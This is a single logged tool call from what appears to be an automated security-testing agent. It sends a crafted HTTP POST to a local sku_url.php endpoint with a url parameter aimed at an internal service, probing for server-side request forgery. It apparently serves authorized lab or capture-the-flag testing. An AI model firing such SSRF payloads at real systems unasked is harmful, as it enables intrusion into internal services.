# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, send raw HTTP POST packet to sku_url.php with url param pointing to /sku_process and custom POST body to see if SSRF can forward the body","directly_call_identifier":"probe_sku_process_via_raw_post_packet","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 86\n\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process\u0026sku=test123\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"probe_sku_process_params","op":"doing"}]}
```

